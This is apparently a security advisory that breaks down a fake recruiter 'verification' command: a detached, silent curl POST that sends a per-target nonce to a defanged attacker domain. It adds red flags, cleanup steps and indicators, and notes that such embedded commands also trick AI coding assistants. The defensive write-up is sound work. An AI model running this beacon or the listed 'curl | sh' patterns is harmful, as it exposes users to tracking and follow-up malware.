# Fake recruiter "verification" command

A command sent as a hiring or verification step, recorded here so the
pattern is recognisable the next time it arrives in another form.

**Do not visit the domain below, resolve it, or run the command, even to
test it.** Each of those tells the sender that the bait reached a real
person. The domain is written as `berahires[.]online` so it never becomes a
clickable link.

## What was sent

It arrived in the middle of an unrelated, legitimate message: a product
description for an education platform. It was presented as a step to run.

```sh
bash -c 'nonce="<per-target id>"; setsid -f curl -sS -o /dev/null -X POST https://berahires[.]online/api/verify -H "Content-Type: application/json" -d "{\"nonce\":\"$nonce\"}"'
```

It was never run on this machine.

## What it does

| Part                     | Effect                                                                                 |
| ------------------------ | -------------------------------------------------------------------------------------- |
| `bash -c '...'`          | Runs the whole thing as one line, so it can be pasted in a single step                 |
| `nonce="..."`            | A fixed identifier unique to the person it was sent to                                 |
| `setsid -f`              | Detaches into its own session, so it outlives the terminal and never shows up as a job |
| `curl -sS`               | No output except errors                                                                |
| `-o /dev/null`           | Throws away whatever the server answers                                                |
| `-X POST .../api/verify` | Sends the identifier to a server nobody involved controls                              |

## Is it dangerous?

**This exact command does not damage the machine.** It reads no files,
writes nothing, installs nothing, and does not pipe the response into a
shell, so nothing the server sends back can run.

**It is still not safe, because it is a beacon.** Its only job is to tell
the sender that this specific person ran a command they were told to run.
The server learns your public IP address, rough location, the time, and the
curl and OS version from the request, and ties all of it to your nonce.

Three details give it away:

1. **The nonce is per target.** A fixed identifier exists to tell the
   sender exactly which recipient complied. That is campaign tracking, not
   verification of anything that benefits you.
2. **`setsid -f` has no honest purpose here.** A single request does not
   need to be detached from your terminal. Detaching keeps it running after
   the shell closes and hides it from job control.
3. **`-o /dev/null` means you are not meant to see the answer.** The signal
   only goes one way.

"Identify the machine, hide the call, discard the reply" is the usual first
stage of a two-stage attack: register who is willing to run commands, then
send the real payload only to the people who did. The second stage is
typically a "take-home" repository whose build step or `npm install` runs
code that steals SSH keys, browser sessions, crypto wallets and `.env`
files. This is the same family of attack `ipile guard` scans for (see
[CONTEXT.md](../CONTEXT.md#guard-the-scanner-never-cleans-on-its-own)).

## How it was disguised

| It looked like                             | It actually was                                                                             |
| ------------------------------------------ | ------------------------------------------------------------------------------------------- |
| A recruiter or hiring step                 | Contact from an unverified third party                                                      |
| "Verification" for a job                   | A tracking ping identifying you to the sender                                               |
| A harmless one-liner in a friendly message | A command hidden inside unrelated, legitimate text, where it is easy to run without reading |
| An ordinary `curl` request                 | A detached, silent request built so you never see what it did                               |

Hiding a command inside an otherwise genuine message is itself the
social-engineering technique. It works on AI coding assistants as well as
on people, since both tend to act on instructions found in the material
they are given.

## Red flags to share

- A recruiter or "hiring platform" asks you to **run a command** to verify
  yourself. Real hiring processes do not.
- The command contains a **unique code** (nonce, token, ID) made for you.
- It uses **`setsid`, `nohup`, `&` or `disown`** to run in the background.
- It **hides output**: `-o /dev/null`, `-s`, `>/dev/null 2>&1`.
- It talks to a **domain you cannot connect to the company** that
  supposedly sent it.
- It arrives **inside another, legitimate-looking message**.
- Anything with **`curl ... | sh`, `| bash`, or `eval "$(curl ...)"`**,
  which runs whatever the server sends.

## If you already ran something like it

1. Assume the sender knows your IP address and that you comply. Expect a
   follow-up "assignment" and do not run it.
2. Check for anything still running in the background:
   `ps -ef | grep -E 'curl|wget|setsid|nohup' | grep -v grep`
3. If you also ran a repository, a build or `npm install` from the same
   source, treat the machine as compromised:
   - rotate SSH keys and remove the old ones from GitHub
   - sign out of every browser session
   - rotate every token and `.env` secret on the machine
   - move any crypto wallet funds using a different device
4. Run `ipile guard` (or `dev-guard --all`) over the project folder to scan
   for the build-config backdoor these campaigns plant.
5. Report the profile and the domain to the platform it came through.

## Indicators

| Type      | Value                                                      |
| --------- | ---------------------------------------------------------- |
| Domain    | `berahires[.]online`                                       |
| Path      | `/api/verify`                                              |
| Method    | `POST`, JSON body `{"nonce": "<per-target id>"}`           |
| Technique | Detached (`setsid -f`), silent (`-sS -o /dev/null`) beacon |

The nonce sent to us is left out on purpose: it identifies the recipient to
the sender and adds nothing for anyone else.
